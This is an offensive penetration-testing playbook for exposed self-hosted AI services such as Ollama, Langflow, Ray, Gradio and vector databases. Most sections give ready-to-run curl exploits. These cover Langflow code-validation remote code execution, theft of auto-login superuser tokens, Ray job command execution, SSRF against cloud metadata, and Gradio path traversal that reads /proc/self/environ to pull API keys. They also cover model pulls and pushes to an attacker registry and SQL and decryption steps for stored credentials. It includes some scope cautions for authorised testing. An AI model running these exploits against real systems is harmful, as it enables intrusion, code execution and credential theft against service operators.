## Exposed Self-Hosted AI Services — Field Playbook

## Triage Order

| # | Technique | Impact | Safe proof |
|---|-----------|--------|-----------|
| 1 | Fingerprint product/version | Routes exposure | Unauth GET, no state change |
| 2 | Read-only API abuse (model list, docs, collections) | Secret/data leak | GET, no writes |
| 3 | Auto-login / default token routes | Full admin | GET token route |
| 4 | Code-exec-by-design endpoints (validate, jobs) | RCE | DNS callback |
| 5 | File serving / traversal | Secret leak | Range-limited read |
| 6 | Registry pull / push | Path traversal, model theft | Pull to own registry |
| 7 | Vector DB write | Persistent prompt injection | Create+delete empty collection |

**Global preconditions.** All techniques below assume unauthenticated network reachability to the service. Confirm reachability and identify the product first; a version mismatch invalidates every version-conditional check.

---

## Fingerprinting AI Services

**When to use:** First action on any target with AI-looking ports, banners, or JS bundles referencing AI endpoints.

1. Probe the default ports with no credentials. Any JSON body containing the expected fields identifies product and often version.
2. Repeat each request under any path prefix discovered in JavaScript bundles or API docs (common: `/ollama/`, `/ray/`, `/v1/`).

| Product | Default port | Unauth request | Identifying fields |
|---|---|---|---|
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | version JSON, model list |
| Langflow | 7860 | `GET /api/v1/version` | langflow version JSON |
| Gradio | 7860 | `GET /config` | component IDs, gradio version |
| Ray dashboard | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, job list |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | heartbeat, chroma version |
| Qdrant | 6333 | `GET /`, `GET /collections` | qdrant version, collections |
| Weaviate | 8080 | `GET /v1/meta`, `GET /v1/schema` | version, classes |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | collection list, or auth error |

```bash
curl -s http://target:11434/api/version
curl -s http://target:7860/api/v1/version
curl -s http://target:7860/config | head -c 400
curl -s http://target:8265/api/version
curl -s http://target:8000/api/v2/version
curl -s http://target:6333/
curl -s http://target:8080/v1/meta
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Content-Type: application/json' -d '{}'
```

---

## Ollama Unauthenticated Management API

**When to use:** Target runs Ollama (confirmed by `/api/version`). Precondition: `OLLAMA_HOST` binding is not restricted to `127.0.0.1`, and the Docker publish maps the port on all host interfaces (`-p 11434:11434` without a host IP). No built-in auth exists.

1. List models. A credential-free model list already proves exposure and enumerates private custom models.
2. Read model metadata. `/api/show` returns the Modelfile, template, and often the internal system prompt.
3. Read running models via `/api/ps`.
4. Confirm outbound registry fetches with a pull pointed at your own registry — only look for the callback, do not keep the model.
5. Model theft: push to your registry **only with written scope approval**.

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/ps
curl -s http://target:11434/api/show -d '{"model":"llama3"}'
# Outbound fetch to a registry you control
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

**Route impact map**

| Route | Impact |
|---|---|
| `GET /api/tags`, `GET /api/ps` | Enumerate local/loaded models incl. private ones |
| `POST /api/show` | Modelfile, template, system prompt |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Free inference on victim hardware |
| `POST /api/pull`, `/api/push` | Pull from / push to attacker-chosen registry |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Create, overwrite, delete models |

**Do not** call `create`, `copy`, or `delete` on production targets. Do not run inference payloads containing live customer data.

---

## Ollama Registry Manifest Path Traversal (CVE-2024-37032)

**When to use:** Ollama version **< 0.1.34** (fixed in 0.1.34) **and** the host can pull from arbitrary registries.

1. Precondition: server stores blobs using values taken verbatim from the remote manifest. In the vulnerable build the manifest digest became a filename with no validation, so `../` sequences escape the blobs directory.
2. Impact: write files outside the blobs directory; in the Docker image the process runs as root (no `USER` instruction, `EXPOSE 11434` only), so writes land as root.
3. Escalation path seen in the wild: write a shared library and add it to `/etc/ld.so.preload`, then trigger a new process via `/api/chat` so the library loads.
4. Reverse variant: push a planted manifest whose digest points at a local file, and the server uploads that file to your registry.
5. Verify path handling from the response/status only; do not plant persistence on a real target unless explicitly in scope.

**Checklist:** version < 0.1.34? binds outside loopback? pulls from arbitrary registries (e.g. `insecure:true`, non-default registries)? runs as root in container?

---

## Langflow Code-Validation RCE (CVE-2025-3248)

**When to use:** Langflow version **< 1.3.0** (unauthenticated before 1.3.0) or any build whose `POST /api/v1/validate/code` accepts code with no auth.

1. Precondition: the endpoint "validates" code by parsing with `ast` and running only function *definitions* via `exec()`. Python evaluates decorators and default-argument values at definition time, so code in either position executes even though the function body never runs.
2. Exfiltrate output by raising an exception containing the command result — the endpoint returns the raised message in the response.
3. Prefer a DNS callback as proof of execution instead of command output.
4. Apply the same test to any endpoint that compiles, lints, or "checks" user code.

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
-d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
-d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n pass"}'
```

---

## Langflow Auto-Login Superuser Token (CVE-2026-9103) and Chain to RCE (CVE-2026-9198)

**When to use:** Langflow OSS **1.0.0–1.10.0**, or any deployment with `AUTO_LOGIN` enabled (development branches keep it on even when current release packages and images disable it and require a superuser password).

1. Request the auto-login route. With `AUTO_LOGIN` enabled it returns superuser tokens to any caller; when disabled it answers `Auto login is disabled.`
2. Confirm the token works against a low-impact identity route.
3. Even without code execution, a superuser token exposes every flow and all stored provider credentials.
4. Chain with the code-validation route above to restore unauthenticated RCE.

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

**Precondition matrix**

| Condition | Result |
|---|---|
| `AUTO_LOGIN` on + validate route open | Unauth RCE |
| `AUTO_LOGIN` on, validate patched | Unauth admin + credential theft |
| `AUTO_LOGIN` off | Route disabled; pivot to code-exec chains |

---

## Recovering Langflow Encrypted Variables

**When to use:** You already have code execution inside the Langflow process/container.

1. Locate the instance secret: `LANGFLOW_SECRET_KEY` env var, or the generated secret file (observed at `/app/data/.cache/langflow/secret_key` in one container layout — path depends on deployment).
2. Locate the database (Langflow's own DB in the data volume) and query credential rows; `user_id` identifies the owner of each stored secret.
3. Decrypt with the installed Langflow release's own decryption helper (`get_fernet_for_decryption()`) rather than deriving the Fernet key yourself — the correct derivation depends on both key length and release version.
4. Key derivation history (relevant when using raw Fernet): through **1.10.0**, secrets shorter than 32 characters produced a Fernet key via seeded Python `random`; from **1.10.1** new encryption derives the key with SHA-256, while `get_fernet_for_decryption()` retains a legacy-key fallback for older ciphertext. Longer secrets take a separate base64-padding branch.

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

---

## Ray Jobs API Remote Execution (CVE-2023-48022)

**When to use:** Target exposes the Ray dashboard (8265) and the version is unpatched for the auth rollout. Precondition: the Jobs API accepts an entrypoint shell command and runs it on the cluster.

1. Check version and launch mode first — do not assume the dashboard is open:
   - `RAY_AUTH_MODE=token` optional auth added in **2.52.0**.
   - **2.59**: token auth on by default for local clusters started with `ray.init()`; `ray start --head` without an available token can still start unauthenticated.
   - **2.61**: broader default-authentication rollout documented.
2. Read the version and the existing job list. Existing entrypoints often contain secrets.
3. Confirm execution with a DNS callback entrypoint, only if the scope permits code execution on the cluster.
4. Use the callback only; avoid destructive or resource-heavy entrypoints.

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
-d '{"entrypoint":"nslookup <your-host>","runtime_env":{}}'
```

---

## Ray Dashboard SSRF and Log File Read (pre-2.8.1)

**When to use:** Ray **< 2.8.1** (tested against 2.6.3 and 2.8.0) with the dashboard reachable.

1. Precondition: `/log_proxy?url=` fetched any HTTP(S) URL without authentication — use it to reach cloud metadata endpoints.
2. Precondition: `/api/v0/logs/file` accepted an arbitrary filename path without authentication — use it to read cluster files (config, secrets in env files).
3. Prefer reading a harmless file (e.g. cluster config) over credentials-heavy files unless scope says otherwise.

```bash
curl -s 'http://target:8265/log_proxy?url=http://169.254.169.254/latest/meta-data/'
curl -s 'http://target:8265/api/v0/logs/file?filename=../../etc/passwd'
```

---

## Gradio Path Traversal via /file= (CVE-2023-51449)

**When to use:** Gradio **4.0–4.10** (4.10.1 fixed) or any build whose file route only checks that the resolved path starts inside the temp upload folder.

1. Precondition: the route checks a prefix only; uploading a file creates a subdirectory you can climb out of with `../` or `%2e%2e%2f`.
2. Upload a file first so the subdirectory exists.
3. Send the traversal request with `curl --path-as-is` so the client does not normalize the path.
4. Read `/proc/self/environ` first on containerized/Hugging Face Spaces targets — Space secrets are environment variables, so it is the highest-value file.

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s 'http://target:7860/file=../../../../../../proc/self/environ' --path-as-is
```

---

## Gradio /component_server Arbitrary Method Dispatch

**When to use:** Gradio **< 4.13.0**. Precondition: the endpoint resolves a helper by name with `getattr(component, fn_name)` from user input, so internal helpers are callable without auth.

1. Enumerate component IDs from `/config`.
2. Call internal helpers by name. In **4.3–4.12**, `move_resource_to_block_cache` copies any local file into the cache, which `/file=` then serves.
3. In **3.47–3.50.2**, other helpers provided arbitrary file read and full-read SSRF.
4. A fixed server answers `Function not found.` for helpers not marked as server functions — use that string to confirm the patch.

```bash
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
-d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=/etc/hostname'
```

---

## Gradio /proc/self/environ via Range Header

**When to use:** Gradio on Hugging Face Spaces, or any containerized Gradio app where env vars hold API keys.

1. Precondition: file serving reachable (see traversal and component_server techniques above).
2. Request `/proc/self/environ` with a Range header to read it in chunks when the response is truncated.
3. Extract `HF_TOKEN`, provider keys, and Space secrets from the response.

```bash
curl -s -H 'Range: bytes=0-2000' 'http://target:7860/file=/proc/self/environ'
```

---

## Vector Database Anonymous Access

**When to use:** Target runs Qdrant, Chroma, Weaviate, or Milvus as the backing store for a RAG pipeline. Read access leaks the original document text, embeddings, user identifiers, and tenant names.

1. Enumerate with no credentials first. Data returned without credentials proves exposure.
2. Where auth is enabled, assess the default account separately and treat its use as a distinct finding.
3. Verify write access only with a clearly named, empty collection that you create and immediately delete, and only when scope allows it. Write access enables persistent indirect prompt injection via retrieved chunks.

| Product | Auth default | Credential location | Notes |
|---|---|---|---|
| Qdrant | None; self-deployed listens on all interfaces | `api-key` header or `Authorization: Bearer` | Read-only and per-collection keys may exist |
| Chroma | Disabled | `Authorization` or `X-Chroma-Token` | Rust frontend not affected by CVE-2026-45829 |
| Weaviate | Requests without creds authenticate as `user: anonymous` when anonymous access enabled | `Authorization: Bearer` | Inherits the anonymous user's permissions |
| Milvus | Off unless `common.security.authorizationEnabled: true` | `Authorization: Bearer <user>:<pass>` | Default `root` / `Milvus` when enabled |

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<col>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:8080/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

---

## Chroma Pre-Auth Embedding-Function Execution (CVE-2026-45829)

**When to use:** Chroma Python FastAPI server, version **1.0.0 through at least 1.5.8**, with the Rust frontend excluded.

1. Precondition: the collection-creation route builds the client-supplied embedding function **before** the authentication check, so the request is rejected only after the function is constructed.
2. Precondition: the supplied configuration references an attacker-controlled Hugging Face model with `trust_remote_code: true`, so the model's Python is executed during that construction step.
3. Test with a create request carrying an embedding-function configuration, without credentials.
4. Detect success by watching for an outbound fetch to your model repository, not by the HTTP response (the request is rejected).
5. Verify the version before concluding — the Rust frontend was never affected.

```bash
curl -s -X POST http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections \
-H 'Content-Type: application/json' \
-d '{"name":"probe","embedding_function":{"model":"<your-hf-user>/<your-repo>","trust_remote_code":true}}'
```

---

## Version-Conditional Precondition Summary

| Product | Version | Vulnerability / behavior |
|---|---|---|
| Ollama | < 0.1.34 | CVE-2024-37032 registry manifest path traversal |
| Langflow | < 1.3.0 | CVE-2025-3248 unauthenticated `validate/code` RCE |
| Langflow | 1.0.0–1.10.0 | CVE-2026-9103 `AUTO_LOGIN` default-on; chain CVE-2026-9198 for unauth RCE |
| Langflow | ≤ 1.10.0 | Fernet key from seeded `random` for secrets < 32 chars; 1.10.1+ uses SHA-256 with legacy fallback |
| Ray | < 2.8.1 | `/log_proxy?url=` SSRF, `/api/v0/logs/file` arbitrary file read |
| Ray | < 2.52.0 | No token auth at all |
| Ray | 2.52.0–2.60.x | `RAY_AUTH_MODE=token` optional; `ray start --head` may still be unauthenticated |
| Ray | 2.59+ / 2.61+ | Token auth default for `ray.init()`; broader rollout at 2.61 |
| Gradio | 3.47–3.50.2 | Helper-based file read and full-read SSRF |
| Gradio | 4.0–4.10 | CVE-2023-51449 `/file=` traversal |
| Gradio | 4.3–4.12 | `move_resource_to_block_cache` arbitrary file copy |
| Gradio | < 4.13.0 | `/component_server` arbitrary method dispatch |
| Chroma | 1.0.0–1.5.8 | CVE-2026-45829 pre-auth embedding-function execution (Python server only) |
